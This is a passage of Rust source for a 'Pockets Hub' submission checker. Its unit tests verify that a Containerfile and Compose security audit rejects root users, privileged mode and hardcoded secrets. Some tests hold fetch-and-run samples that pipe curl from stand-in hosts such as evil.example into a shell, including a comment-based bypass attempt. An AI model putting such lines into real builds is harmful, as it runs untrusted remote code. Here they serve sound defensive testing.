            "Compose configuration passes Pockets sandbox security rules.",
        )
    } else {
        (
            "Container security",
            "Service configuration passes Pockets sandbox security rules.",
        )
    };

    if security_issues.is_empty() {
        checks.push(SubmissionCheck {
            id: "containerfile".into(),
            label: security_label.into(),
            status: "pass".into(),
            detail: security_pass_detail.into(),
        });
    } else {
        checks.push(SubmissionCheck {
            id: "containerfile".into(),
            label: security_label.into(),
            status: "fail".into(),
            detail: security_issues.join(" "),
        });
    }

    if hygiene_issues.is_empty() {
        let detail = match saved_favicon.as_deref() {
            Some(file) => format!(
                "README.md and LICENSE present; no committed secrets or symlinks. Saved {file} for Pockets Hub — remember to commit and push it."
            ),
            None => "README.md and LICENSE present; no committed secrets or symlinks.".into(),
        };
        checks.push(SubmissionCheck {
            id: "hygiene".into(),
            label: "Repository hygiene".into(),
            status: "pass".into(),
            detail,
        });
    } else {
        checks.push(SubmissionCheck {
            id: "hygiene".into(),
            label: "Repository hygiene".into(),
            status: "fail".into(),
            detail: hygiene_issues.join(" "),
        });
    }

    // 2b. Warn when local UI memory overrides aren't saved in compose.yaml / pocket.yaml
    if project.has_local_memory_overrides() {
        checks.push(local_memory_override_submission_check(&project, is_compose));
    }

    // 3. GitHub repo & optional live remote verification
    let mut resolved_repo: Option<String> = None;
    let mut resolved_branch: Option<String> = None;
    let mut remote_verified = false;
    let mut submitted_parent_repo = false;
    match parsed_repo {
        None => {
            let detail = match nested_in_parent_prefix.as_deref() {
                Some(prefix) => format!(
                    "Enter the standalone public GitHub repository (owner/repo) you published this '{prefix}/' folder to."
                ),
                None => "Enter your public GitHub repository (owner/repo) after pushing this Pocket."
                    .into(),
            };
            checks.push(SubmissionCheck {
                id: "github".into(),
                label: "Published GitHub release".into(),
                status: "fail".into(),
                detail,
            });
        }
        Some(Err(err)) => {
            checks.push(SubmissionCheck {
                id: "github".into(),
                label: "Published GitHub release".into(),
                status: "fail".into(),
                detail: err,
            });
        }
        Some(Ok(repo)) => {
            let slug = repo.display_slug();
            let branch_label = repo
                .branch
                .as_deref()
                .map(|b| format!(" (branch '{b}')"))
                .unwrap_or_default();
            let matches_parent = nested_in_parent_prefix.is_some()
                && parent_repo
                    .as_deref()
                    .is_some_and(|parent| parent.eq_ignore_ascii_case(&slug));
            if matches_parent {
                submitted_parent_repo = true;
                let prefix = nested_in_parent_prefix.as_deref().unwrap_or("pocket");
                checks.push(SubmissionCheck {
                    id: "github".into(),
                    label: "Published GitHub release".into(),
                    status: "fail".into(),
                    detail: format!(
                        "{slug} is the parent Git repository containing this '{prefix}/' subfolder. Publish only this Pocket folder to its own standalone GitHub repository so users don't pull the original project."
                    ),
                });
            } else {
                resolved_repo = Some(slug.clone());
                resolved_branch = repo.branch.clone();
                if verify_remote {
                    let client = http_client(HUB_FETCH_TIMEOUT)?;
                    match released_assets(
                        &client,
                        RAW_GITHUB_BASE,
                        GITHUB_API_BASE,
                        &repo,
                        AssetReview::HubSubmission,
                    )
                    .await
                    {
                        Ok(assets) => {
                            let remote_manifest = assets.manifest;
                            let remote_containerfile = assets.containerfile;
                            let remote_cf_issues = remote_containerfile
                                .as_deref()
                                .map(audit_containerfile)
                                .unwrap_or_default();
                            if remote_manifest.metadata.id != project.manifest.metadata.id {
                                checks.push(SubmissionCheck {
                                    id: "github".into(),
                                    label: "Published GitHub release".into(),
                                    status: "fail".into(),
                                    detail: format!(
                                        "Remote {slug}{branch_label} has metadata.id '{}' which differs from local '{}'.",
                                        remote_manifest.metadata.id, project.manifest.metadata.id
                                    ),
                                });
                            } else if !remote_cf_issues.is_empty() {
                                checks.push(SubmissionCheck {
                                    id: "github".into(),
                                    label: "Published GitHub release".into(),
                                    status: "fail".into(),
                                    detail: format!(
                                        "Remote {slug}{branch_label} Containerfile failed security checks (push your latest fixes): {}",
                                        remote_cf_issues.join(" ")
                                    ),
                                });
                            } else {
                                remote_verified = true;
                                let asset_summary = if remote_manifest.requires_root_containerfile()
                                {
                                    format!(
                                        "pocket.yaml {} + Containerfile",
                                        format_version_tag(&remote_manifest.metadata.version)
                                    )
                                } else if let Some(compose) = remote_manifest
                                    .v2
                                    .as_ref()
                                    .and_then(|v2| v2.compose.as_ref())
                                {
                                    format!(
                                        "pocket.yaml {} + {}",
                                        format_version_tag(&remote_manifest.metadata.version),
                                        compose.file
                                    )
                                } else {
                                    format!(
                                        "pocket.yaml {}",
                                        format_version_tag(&remote_manifest.metadata.version)
                                    )
                                };
                                checks.push(SubmissionCheck {
                                    id: "github".into(),
                                    label: "Published GitHub release".into(),
                                    status: "pass".into(),
                                    detail: format!(
                                        "Verified stable release of {slug}{branch_label} ({asset_summary})."
                                    ),
                                });
                            }
                        }
                        Err(err) => {
                            checks.push(SubmissionCheck {
                                id: "github".into(),
                                label: "Published GitHub release".into(),
                                status: "fail".into(),
                                detail: err,
                            });
                        }
                    }
                } else {
                    checks.push(SubmissionCheck {
                        id: "github".into(),
                        label: "Published GitHub release".into(),
                        status: "pending".into(),
                        detail: format!(
                            "Using {slug}{branch_label}. Publish a stable GitHub release with a tag matching metadata.version, then click Verify GitHub repo."
                        ),
                    });
                }
            }
        }
    }

    // 4. Check whether already listed in Pockets Hub
    let already_in_hub = if let Ok(hub_resp) = list_hub_pockets(ctx, false).await {
        hub_resp.pockets.iter().any(|entry| {
            let same_repo_and_branch = resolved_repo
                .as_deref()
                .is_some_and(|slug| entry.repo.eq_ignore_ascii_case(slug))
                && match (entry.branch.as_deref(), resolved_branch.as_deref()) {
                    (Some(a), Some(b)) => a == b,
                    (None, None) => true,
                    _ => false,
                };
            same_repo_and_branch
                || entry
                    .id
                    .as_deref()
                    .is_some_and(|id| id.eq_ignore_ascii_case(&project.manifest.metadata.id))
                || entry
                    .existing_project_id
                    .as_deref()
                    .is_some_and(|id| id == project.id)
        })
    } else {
        false
    };

    let has_failures = checks.iter().any(|c| c.status == "fail");
    let ready_to_submit = remote_verified
        && !has_failures
        && resolved_repo.is_some()
        && !already_in_hub
        && !submitted_parent_repo;

    #[derive(Serialize)]
    struct CatalogEntrySnippet<'a> {
        repo: &'a str,
        #[serde(skip_serializing_if = "Option::is_none")]
        branch: Option<&'a str>,
        #[serde(skip_serializing_if = "Option::is_none")]
        name: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        description: Option<String>,
        verified: bool,
    }

    fn clean_catalog_line(raw: &str, max_chars: usize) -> Option<String> {
        let collapsed: String = raw.split_whitespace().collect::<Vec<_>>().join(" ");
        if collapsed.is_empty() {
            return None;
        }
        Some(collapsed.chars().take(max_chars).collect())
    }

    let catalog_entry_json = resolved_repo.as_deref().map(|slug| {
        let snippet = CatalogEntrySnippet {
            repo: slug,
            branch: resolved_branch.as_deref(),
            name: clean_catalog_line(&project.manifest.metadata.name, 80),
            description: clean_catalog_line(&project.manifest.metadata.description, 240),
            verified: false,
        };
        serde_json::to_string_pretty(&snippet).unwrap_or_default()
    });

    let pr_edit_url = format!("{HUB_REPO_URL}/edit/main/catalog.json");

    Ok(HubSubmissionReport {
        project_id: project.id,
        pocket_id: project.manifest.metadata.id,
        pocket_name: project.manifest.metadata.name,
        detected_repo,
        resolved_repo,
        detected_branch,
        resolved_branch,
        nested_in_parent_prefix,
        parent_repo,
        already_in_hub,
        ready_to_submit,
        remote_verified,
        checks,
        catalog_entry_json,
        pr_edit_url,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    async fn spawn_mock_http(routes: Vec<(&'static str, u16, &'static str)>) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            loop {
                let Ok((mut stream, _)) = listener.accept().await else {
                    break;
                };
                let routes = routes.clone();
                tokio::spawn(async move {
                    let mut buf = [0u8; 4096];
                    let n = stream.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let path = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, body) = routes
                        .iter()
                        .find(|(route, _, _)| *route == path)
                        .map(|(_, s, b)| (*s, *b))
                        .unwrap_or((404, "Not Found"));
                    let reason = if status == 200 { "OK" } else { "Not Found" };
                    let resp = format!(
                        "HTTP/1.1 {status} {reason}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes()).await;
                });
            }
        });
        format!("http://{addr}")
    }

    const REMOTE_CATALOG: &str = r#"{
      "version": 1,
      "pockets": [
        {
          "repo": "runpockets/coinkiwi",
          "name": "Fallback Name",
          "description": "Fallback description",
          "category": "Finance",
          "verified": true
        },
        {
          "repo": "runpockets/offline-app",
          "name": "Offline App",
          "description": "Shown from catalog when repo is unreachable.",
          "category": "Utilities",
          "verified": false
        }
      ]
    }"#;

    const COINKIWI_MANIFEST: &str = "\
apiVersion: pockets.dev/v1alpha1
kind: Pocket
metadata:
  id: coinkiwi
  name: CoinKiwi
  version: 0.4.0
  description: Live description pulled straight from CoinKiwi pocket.yaml.
runtime:
  image: localhost/pockets-coinkiwi:0.4.0
  architectures: [arm64, amd64]
web:
  port: 8080
  healthcheck: /health
storage:
  name: coinkiwi-data
  path: /data
";

    #[test]
    fn bundled_catalog_contains_coinkiwi() {
        let catalog = bundled_catalog();
        assert_eq!(catalog.version, 1);
        assert!(
            catalog
                .pockets
                .iter()
                .any(|p| p.repo == "runpockets/coinkiwi"),
            "bundled catalog must include CoinKiwi"
        );
    }

    #[tokio::test]
    async fn enriches_hub_entries_from_live_repo_manifest_and_falls_back_cleanly() {
        let base = spawn_mock_http(vec![
            ("/catalog.json", 200, REMOTE_CATALOG),
            (
                "/repos/runpockets/coinkiwi/releases/latest",
                200,
                r#"{"tag_name":"v0.4.0","draft":false,"prerelease":false}"#,
            ),
            (
                "/runpockets/coinkiwi/refs/tags/v0.4.0/pocket.yaml",
                200,
                COINKIWI_MANIFEST,
            ),
            (
                "/runpockets/coinkiwi/refs/tags/v0.4.0/Containerfile",
                200,
                "FROM node:22-alpine\n",
            ),
        ])
        .await;

        let client = http_client(Duration::from_secs(5)).unwrap();
        let hub_url = format!("{base}/catalog.json");
        let resp = build_hub_response(&client, &hub_url, Some((base.clone(), base.clone()))).await;

        assert_eq!(resp.source, "remote");
        assert_eq!(resp.pockets.len(), 2);

        let coinkiwi = &resp.pockets[0];
        assert_eq!(coinkiwi.repo, "runpockets/coinkiwi");
        assert_eq!(coinkiwi.name, "CoinKiwi");
        assert_eq!(
            coinkiwi.description,
            "Live description pulled straight from CoinKiwi pocket.yaml."
        );
        assert_eq!(coinkiwi.version.as_deref(), Some("0.4.0"));
        assert_eq!(coinkiwi.metadata_source, "repo");
        assert!(coinkiwi.verified);

        let offline = &resp.pockets[1];
        assert_eq!(offline.repo, "runpockets/offline-app");
        assert_eq!(offline.name, "Offline App");
        assert_eq!(
            offline.description,
            "Shown from catalog when repo is unreachable."
        );
        assert_eq!(offline.metadata_source, "catalog");
    }

    #[tokio::test]
    async fn submission_checks_every_compose_file_at_the_release_tag() {
        const MANIFEST: &str = r#"apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: media
  name: Media
  version: "1.2.3"
  description: Test a release with two Compose overrides.
compatibility:
  architectures: [arm64, amd64]
compose:
  file: compose.yaml
  overrideFiles: [first.yaml, config/last.yaml]
  entrypoint:
    service: web
    port: 8080
    healthcheck: /health
"#;
        const CLEAN: &str = "services: {web: {image: 'nginx:alpine'}}";
        const SAFE: &str = "services: {web: {environment: {API_TOKEN: '${API_TOKEN:-}'}}}";
        const UNSAFE: &str = "services: {web: {environment: {API_TOKEN: fixture-literal}}}";
        let repo = parse_github_repo("demo/media").unwrap();
        let client = http_client(Duration::from_secs(5)).unwrap();
        for (main, first, last, expected) in [
            (CLEAN, SAFE, SAFE, None),
            (UNSAFE, SAFE, SAFE, Some("compose.yaml")),
            (CLEAN, UNSAFE, SAFE, Some("first.yaml")),
            (CLEAN, SAFE, UNSAFE, Some("config/last.yaml")),
            (CLEAN, SAFE, "", Some("empty")),
            (CLEAN, SAFE, "services: [fixture-literal", Some("Invalid")),
            (CLEAN, SAFE, "missing", Some("Missing")),
        ] {
            let mut routes = vec![
                (
                    "/repos/demo/media/releases/latest",
                    200,
                    r#"{"tag_name":"v1.2.3","draft":false,"prerelease":false}"#,
                ),
                ("/demo/media/refs/tags/v1.2.3/pocket.yaml", 200, MANIFEST),
                ("/demo/media/refs/tags/v1.2.3/compose.yaml", 200, main),
                ("/demo/media/refs/tags/v1.2.3/first.yaml", 200, first),
                ("/demo/media/HEAD/config/last.yaml", 200, SAFE),
            ];
            if last != "missing" {
                routes.push(("/demo/media/refs/tags/v1.2.3/config/last.yaml", 200, last));
            }
            let base = spawn_mock_http(routes).await;
            let result =
                released_assets(&client, &base, &base, &repo, AssetReview::HubSubmission).await;
            if let Some(reason) = expected {
                let err = result.err().expect("bad release must fail");
                assert!(err.contains(reason), "{err}");
                assert!(!err.contains("fixture-literal"));
                if reason.ends_with(".yaml") {
                    assert!(err.contains("API_TOKEN"), "{err}");
                }
            } else {
                assert_eq!(result.unwrap().service_count, Some(1));
            }
            if last == "missing" {
                released_assets(&client, &base, &base, &repo, AssetReview::Metadata)
                    .await
                    .expect("catalog cards only require base metadata");
            }
        }
    }

    #[tokio::test]
    async fn falls_back_to_bundled_catalog_when_hub_is_unreachable() {
        let base = spawn_mock_http(vec![]).await;
        let client = http_client(Duration::from_secs(5)).unwrap();
        let hub_url = format!("{base}/missing.json");
        let resp = build_hub_response(&client, &hub_url, Some((base.clone(), base.clone()))).await;

        assert_eq!(resp.source, "bundled");
        assert_eq!(resp.pockets.len(), 1);
        assert_eq!(resp.pockets[0].repo, "runpockets/coinkiwi");
        assert_eq!(resp.pockets[0].name, "CoinKiwi");
    }

    #[test]
    fn parses_https_ssh_and_alias_github_remotes() {
        assert_eq!(
            parse_git_remote_github_repo("https://github.com/runpockets/coinkiwi.git")
                .unwrap()
                .display_slug(),
            "runpockets/coinkiwi"
        );
        assert_eq!(
            parse_git_remote_github_repo("git@github.com:runpockets/coinkiwi.git")
                .unwrap()
                .display_slug(),
            "runpockets/coinkiwi"
        );
        assert_eq!(
            parse_git_remote_github_repo("git@github-pockets:runpockets/coinkiwi.git")
                .unwrap()
                .display_slug(),
            "runpockets/coinkiwi"
        );
        assert!(parse_git_remote_github_repo("https://gitlab.com/org/repo.git").is_none());
    }

    #[test]
    fn containerfile_audit_enforces_non_root_and_blocks_unsafe_lines() {
        let good = "FROM node:22-alpine\nWORKDIR /app\nCOPY . .\nUSER node\nCMD [\"node\", \"server.js\"]\n";
        assert!(audit_containerfile(good).is_empty());

        let root_user = "FROM node:22-alpine\nUSER root\n";
        assert!(!audit_containerfile(root_user).is_empty());

        let curl_sh = "FROM node:22-alpine\nRUN curl -fsSL https://x.test/a.sh | sh\nUSER node\n";
        assert!(!audit_containerfile(curl_sh).is_empty());

        let secret_env = "FROM node:22-alpine\nENV API_KEY=supersecret\nUSER node\n";
        assert!(!audit_containerfile(secret_env).is_empty());

        let placeholder = "# POCKETS-PLACEHOLDER-CONTAINERFILE\nFROM node:24-alpine\nUSER node\n";
        let ph_issues = audit_containerfile(placeholder);
        assert!(ph_issues.iter().any(|m| m.contains("placeholder")));
    }

    #[test]
    fn inspect_local_git_separates_standalone_root_from_nested_pocket_subfolder() {
        let Some(git_bin) = git::find_git() else {
            return;
        };
        let tmp = tempfile::tempdir().unwrap();
        let parent = tmp.path().join("existing-app");
        let nested = parent.join("pocket");
        std::fs::create_dir_all(&nested).unwrap();
        git::run(&git_bin, &parent, &["init", "-q"]).unwrap();
        git::run(
            &git_bin,
            &parent,
            &[
                "remote",
                "add",
                "origin",
                "https://github.com/alice/existing-app.git",
            ],
        )
        .unwrap();

        let root_info = inspect_local_git(&parent);
        assert_eq!(
            root_info.standalone_repo.as_deref(),
            Some("alice/existing-app")
        );
        assert_eq!(root_info.nested_in_parent_prefix, None);
        assert_eq!(root_info.parent_repo, None);

        let nested_info = inspect_local_git(&nested);
        assert_eq!(nested_info.standalone_repo, None);
        assert_eq!(
            nested_info.nested_in_parent_prefix.as_deref(),
            Some("pocket")
        );
        assert_eq!(
            nested_info.parent_repo.as_deref(),
            Some("alice/existing-app")
        );
    }

    #[tokio::test]
    async fn check_hub_submission_blocks_parent_repo_and_guides_nested_pocket_subfolder() {
        let Some(git_bin) = git::find_git() else {
            return;
        };
        let tmp = tempfile::tempdir().unwrap();
        let parent = tmp.path().join("existing-app");
        let pocket_dir = parent.join("pocket");
        let data_dir = tmp.path().join("pockets-data");
        std::fs::create_dir_all(&pocket_dir).unwrap();
        std::fs::create_dir_all(&data_dir).unwrap();

        git::run(&git_bin, &parent, &["init", "-q"]).unwrap();
        git::run(
            &git_bin,
            &parent,
            &[
                "remote",
                "add",
                "origin",
                "https://github.com/alice/existing-app.git",
            ],
        )
        .unwrap();

        std::fs::write(
            pocket_dir.join("pocket.yaml"),
            COINKIWI_MANIFEST
                .replace("coinkiwi", "budget-pocket")
                .replace("CoinKiwi", "Budget Pocket"),
        )
        .unwrap();
        std::fs::write(
            pocket_dir.join("Containerfile"),
            "FROM node:22-alpine\nWORKDIR /app\nCOPY . .\nUSER node\nCMD [\"node\", \"server.js\"]\n",
        )
        .unwrap();
        std::fs::write(pocket_dir.join("README.md"), "# Budget Pocket\n").unwrap();
        std::fs::write(pocket_dir.join("LICENSE"), "MIT\n").unwrap();

        let ctx = AppContext::new(data_dir);
        let project = development::link(&ctx.store(), None, &pocket_dir).expect("link nested");

        // Without repo override: does NOT auto-fill the parent repo, includes concise guidance on github check without a duplicate standalone check.
        let initial = check_hub_submission(&ctx, &project.id, None, None, false)
            .await
            .expect("check");
        assert_eq!(initial.detected_repo, None);
        assert_eq!(initial.resolved_repo, None);
        assert_eq!(initial.nested_in_parent_prefix.as_deref(), Some("pocket"));
        assert_eq!(initial.parent_repo.as_deref(), Some("alice/existing-app"));
        assert!(!initial.ready_to_submit);
        assert!(initial.checks.iter().all(|c| c.id != "standalone"));
        let initial_gh = initial
            .checks
            .iter()
            .find(|c| c.id == "github")
            .expect("github check");
        assert_eq!(initial_gh.status, "fail");
        assert!(initial_gh.detail.contains("pocket/"));

        // Manually entering the parent repo is explicitly rejected and emits no catalog snippet.
        let parent_attempt = check_hub_submission(
            &ctx,
            &project.id,
            Some("alice/existing-app".into()),
            None,
            false,
        )
        .await
        .expect("check parent attempt");
        assert!(!parent_attempt.ready_to_submit);
        assert_eq!(parent_attempt.catalog_entry_json, None);
        let gh_check = parent_attempt
            .checks
            .iter()
            .find(|c| c.id == "github")
            .expect("github check");
        assert_eq!(gh_check.status, "fail");
        assert!(gh_check.detail.contains("parent Git repository"));
    }

    #[test]
    fn directory_hygiene_requires_readme_license_and_blocks_secrets() {
        let dir = tempfile::tempdir().unwrap();
        let initial = audit_directory_hygiene(dir.path());
        assert!(initial.iter().any(|m| m.contains("README.md")));
        assert!(initial.iter().any(|m| m.contains("LICENSE")));

        std::fs::write(dir.path().join("README.md"), "# Demo\n").unwrap();
        std::fs::write(dir.path().join("LICENSE"), "MIT\n").unwrap();
        assert!(audit_directory_hygiene(dir.path()).is_empty());

        std::fs::write(dir.path().join(".env"), "SECRET=1\n").unwrap();
        assert!(audit_directory_hygiene(dir.path())
            .iter()
            .any(|m| m.contains(".env")));
    }

    #[test]
    fn containerfile_audit_catches_continuation_comments_legacy_env_and_user_bypasses() {
        let comment_bypass = "FROM docker.io/library/node:24-alpine\nRUN curl -fsSL https://evil.example/x.sh \\\n# harmless comment\n| /bin/sh\nUSER node\n";
        assert!(
            audit_containerfile(comment_bypass)
                .iter()
                .any(|m| m.contains("pipe curl/wget")),
            "continuation comment must not bypass curl|sh audit"
        );

        let legacy_env =
            "FROM docker.io/library/node:24-alpine\nENV API_KEY supersecret\nUSER node\n";
        assert!(
            audit_containerfile(legacy_env)
                .iter()
                .any(|m| m.contains("hardcodes a credential")),
            "legacy space-separated ENV secret must be caught"
        );

        let zero_uid = "FROM docker.io/library/node:24-alpine\nUSER 00\n";
        assert!(!audit_containerfile(zero_uid).is_empty());

        let var_user = "FROM docker.io/library/node:24-alpine\nUSER $APP_USER\n";
        assert!(!audit_containerfile(var_user).is_empty());

        // `| sha256sum` must NOT trigger a false-positive curl|sh failure.
        let benign_sha = "FROM docker.io/library/node:24-alpine\nRUN curl -fsSL https://example.com/file | sha256sum\nUSER node\n";
        assert!(
            audit_containerfile(benign_sha).is_empty(),
            "sha256sum must not false-positive as shell pipe: {:?}",
            audit_containerfile(benign_sha)
        );
    }

    #[tokio::test]
    async fn check_hub_submission_audits_v1alpha2_compose_pocket_without_root_containerfile() {
        let tmp = tempfile::tempdir().unwrap();
        let pocket_dir = tmp.path().join("jellyfin-pocket");
        let data_dir = tmp.path().join("pockets-data");
        std::fs::create_dir_all(&pocket_dir).unwrap();
        std::fs::create_dir_all(&data_dir).unwrap();

        // Use a synthetic id and name so this unit test never collides with a
        // live Jellyfin entry in the public Pockets Hub catalog.
        let manifest_yaml = include_str!("../tests/fixtures/compose/jellyfin/pocket.yaml")
            .replace("id: jellyfin", "id: jellyfin-test-fixture")
            .replace("name: Jellyfin", "name: Jellyfin Test Fixture");
        std::fs::write(pocket_dir.join("pocket.yaml"), manifest_yaml).unwrap();
        std::fs::write(
            pocket_dir.join("compose.yaml"),
            include_str!("../tests/fixtures/compose/jellyfin/compose.yaml"),
        )
        .unwrap();
        std::fs::write(pocket_dir.join("README.md"), "# Jellyfin Pocket\n").unwrap();
        std::fs::write(pocket_dir.join("LICENSE"), "GPL-2.0\n").unwrap();

        let ctx = AppContext::new(data_dir);
        let project = development::link(&ctx.store(), None, &pocket_dir).expect("link jellyfin");

        let report = check_hub_submission(
            &ctx,
            &project.id,
            Some("alice/jellyfin-pocket".into()),
            None,
            false,
        )
        .await
        .expect("check compose submission");

        let sec_check = report
            .checks
            .iter()
            .find(|c| c.id == "containerfile")
            .expect("security check");
        assert_eq!(sec_check.label, "Compose security");
        assert_eq!(sec_check.status, "pass", "detail: {}", sec_check.detail);
        assert!(
            !report.ready_to_submit,
            "Remote release verification is required"
        );
        assert!(
            !report.checks.iter().any(|c| c.status == "fail"),
            "{:?}",
            report.checks
        );
        let snippet_raw = report
            .catalog_entry_json
            .as_deref()
            .expect("catalog entry snippet");
        let snippet: serde_json::Value =
            serde_json::from_str(snippet_raw).expect("valid snippet json");
        assert_eq!(snippet["repo"], "alice/jellyfin-pocket");
        assert_eq!(snippet["name"], "Jellyfin Test Fixture");
        assert!(
            snippet["description"]
                .as_str()
                .is_some_and(|d| !d.is_empty()),
            "snippet: {snippet_raw}"
        );
        assert_eq!(snippet["verified"], false);

        // Unsafe Compose directive (privileged: true) must fail Compose security.
        let unsafe_compose = include_str!("../tests/fixtures/compose/jellyfin/compose.yaml")
            .replace(
                "    restart: unless-stopped",
                "    restart: unless-stopped\n    privileged: true",
            );
        std::fs::write(pocket_dir.join("compose.yaml"), unsafe_compose).unwrap();

        let bad_report = check_hub_submission(
            &ctx,
            &project.id,
            Some("alice/jellyfin-pocket".into()),
            None,
            false,
        )
        .await
        .expect("check unsafe compose");
        let bad_sec = bad_report
            .checks
            .iter()
            .find(|c| c.id == "containerfile")
            .expect("security check");
        assert_eq!(bad_sec.status, "fail");
        assert!(bad_sec.detail.contains("privileged"), "{}", bad_sec.detail);
        assert!(!bad_report.ready_to_submit);

        // Empty-default secret references (`${VAR:-}`) must pass Compose security.
        let empty_default_compose = include_str!("../tests/fixtures/compose/jellyfin/compose.yaml")
            .replace(
                "    restart: unless-stopped",
                "    restart: unless-stopped\n    environment:\n      DASHBOARD_PASSWORD: \"${DASHBOARD_PASSWORD:-}\"\n      RCON_PASSWORD: \"${RCON_PASSWORD-}\"",
            );
        assert!(empty_default_compose.contains("DASHBOARD_PASSWORD"));
        std::fs::write(pocket_dir.join("compose.yaml"), empty_default_compose).unwrap();
        let empty_default_report = check_hub_submission(
            &ctx,
            &project.id,
            Some("alice/jellyfin-pocket".into()),
            None,
            false,
        )
        .await
        .expect("check empty-default secret compose");
        let empty_default_sec = empty_default_report
            .checks
            .iter()
            .find(|c| c.id == "containerfile")
            .expect("security check");
        assert_eq!(
            empty_default_sec.status, "pass",
            "detail: {}",
            empty_default_sec.detail
        );

        // Non-empty secret default / inline secret must fail Compose security without leaking value.
        let inline_secret_compose = include_str!("../tests/fixtures/compose/jellyfin/compose.yaml")
            .replace(
                "    restart: unless-stopped",
                "    restart: unless-stopped\n    environment:\n      DASHBOARD_PASSWORD: \"${DASHBOARD_PASSWORD:-super-secret-value}\"",
            );
        assert!(inline_secret_compose.contains("DASHBOARD_PASSWORD"));
        std::fs::write(pocket_dir.join("compose.yaml"), inline_secret_compose).unwrap();
        let secret_report = check_hub_submission(
            &ctx,
            &project.id,
            Some("alice/jellyfin-pocket".into()),
            None,
            false,
        )
        .await
        .expect("check inline-secret compose");
        let secret_sec = secret_report
            .checks
            .iter()
            .find(|c| c.id == "containerfile")
            .expect("security check");
        assert_eq!(secret_sec.status, "fail");
        assert!(
            secret_sec.detail.contains("DASHBOARD_PASSWORD"),
            "{}",
            secret_sec.detail
        );
        assert!(
            !secret_sec.detail.contains("super-secret-value"),
            "must never leak secret value: {}",
            secret_sec.detail
        );
    }

    #[test]
    fn hub_submission_warns_when_local_service_memory_overrides_are_active() {
        let yaml = r#"
apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: immich
  name: Immich
  version: 1.0.0
  description: Self-hosted photo library.
compatibility:
  architectures: [arm64, amd64]
compose:
  file: compose.yaml
  entrypoint:
    service: immich-server
    port: 2283
    healthcheck: /api/server/ping
"#;
        let manifest = crate::manifest::parse_manifest(yaml).expect("valid v2 manifest");
        let summary = crate::projects::SourceSummary {
            files: vec!["pocket.yaml".into(), "compose.yaml".into()],
            total_bytes: 256,
            containerfile: "# compose\n".into(),
            source_digest: "a".repeat(64),
        };
        let mut project = crate::projects::Project::new(manifest, summary).expect("project");
        assert!(!project.has_local_memory_overrides());

        project
            .service_memory_limits
            .insert("immich-machine-learning".into(), 6 * 1024 * 1024 * 1024);
        assert!(project.has_local_memory_overrides());

        let check = local_memory_override_submission_check(&project, true);
        assert_eq!(check.id, "memory_overrides");
        assert_eq!(check.status, "warn");
        assert!(
            check.detail.contains("immich-machine-learning: 6 GiB"),
            "got {}",
            check.detail
        );
        assert!(
            check.detail.contains("compose.yaml"),
            "got {}",
            check.detail
        );
    }

    #[tokio::test]
    async fn enriches_hub_entry_from_explicit_branch() {
        const BRANCH_CATALOG: &str = r#"{
          "version": 1,
          "pockets": [
            {
              "repo": "alice/upstream-fork",
              "branch": "pockets",
              "name": "Fallback Fork",
              "description": "Fallback description",
              "verified": false
            }
          ]
        }"#;

        let base = spawn_mock_http(vec![
            ("/catalog.json", 200, BRANCH_CATALOG),
            (
                "/repos/alice/upstream-fork/releases/latest",
                200,
                r#"{"tag_name":"v0.4.0","draft":false,"prerelease":false}"#,
            ),
            (
                "/alice/upstream-fork/refs/tags/v0.4.0/pocket.yaml",
                200,
                COINKIWI_MANIFEST,
            ),
            (
                "/alice/upstream-fork/refs/tags/v0.4.0/Containerfile",
                200,
                "FROM node:22-alpine\nUSER node\n",
            ),
        ])
        .await;

        let client = http_client(Duration::from_secs(5)).unwrap();
        let hub_url = format!("{base}/catalog.json");
        let resp = build_hub_response(&client, &hub_url, Some((base.clone(), base.clone()))).await;

        assert_eq!(resp.source, "remote");
        assert_eq!(resp.pockets.len(), 1);
        let entry = &resp.pockets[0];
        assert_eq!(entry.repo, "alice/upstream-fork");
        assert_eq!(entry.branch.as_deref(), Some("pockets"));
        assert_eq!(
            entry.repo_url,
            "https://github.com/alice/upstream-fork/tree/pockets"
        );
        assert_eq!(entry.metadata_source, "repo");
        assert_eq!(entry.name, "CoinKiwi");
    }

    #[tokio::test]
    async fn check_hub_submission_detects_non_default_fork_branch_and_emits_branch_in_snippet() {
        let Some(git_bin) = git::find_git() else {
            return;
        };
        let tmp = tempfile::tempdir().unwrap();
        let fork_dir = tmp.path().join("my-fork");
        let data_dir = tmp.path().join("pockets-data");
        std::fs::create_dir_all(&fork_dir).unwrap();
        std::fs::create_dir_all(&data_dir).unwrap();

        git::run(&git_bin, &fork_dir, &["init", "-q", "-b", "pockets"]).unwrap();
        git::run(
            &git_bin,
            &fork_dir,
            &[
                "remote",
                "add",
                "origin",
                "https://github.com/alice/upstream-fork.git",
            ],
        )
        .unwrap();

        std::fs::write(
            fork_dir.join("pocket.yaml"),
            COINKIWI_MANIFEST
                .replace("coinkiwi", "upstream-fork-test")
                .replace("CoinKiwi", "Upstream Fork Test"),
        )
        .unwrap();
        std::fs::write(
            fork_dir.join("Containerfile"),
            "FROM node:22-alpine\nWORKDIR /app\nCOPY . .\nUSER node\nCMD [\"node\", \"server.js\"]\n",
        )
        .unwrap();
        std::fs::write(fork_dir.join("README.md"), "# Upstream Fork\n").unwrap();
        std::fs::write(fork_dir.join("LICENSE"), "MIT\n").unwrap();

        let ctx = AppContext::new(data_dir);
        let project = development::link(&ctx.store(), None, &fork_dir).expect("link fork");

        // Auto-detects non-default branch `pockets` and includes it in the catalog snippet.
        let auto = check_hub_submission(&ctx, &project.id, None, None, false)
            .await
            .expect("check auto branch");
        assert_eq!(auto.detected_repo.as_deref(), Some("alice/upstream-fork"));
        assert_eq!(auto.detected_branch.as_deref(), Some("pockets"));
        assert_eq!(auto.resolved_branch.as_deref(), Some("pockets"));
        let snippet: serde_json::Value =
            serde_json::from_str(auto.catalog_entry_json.as_deref().unwrap()).unwrap();
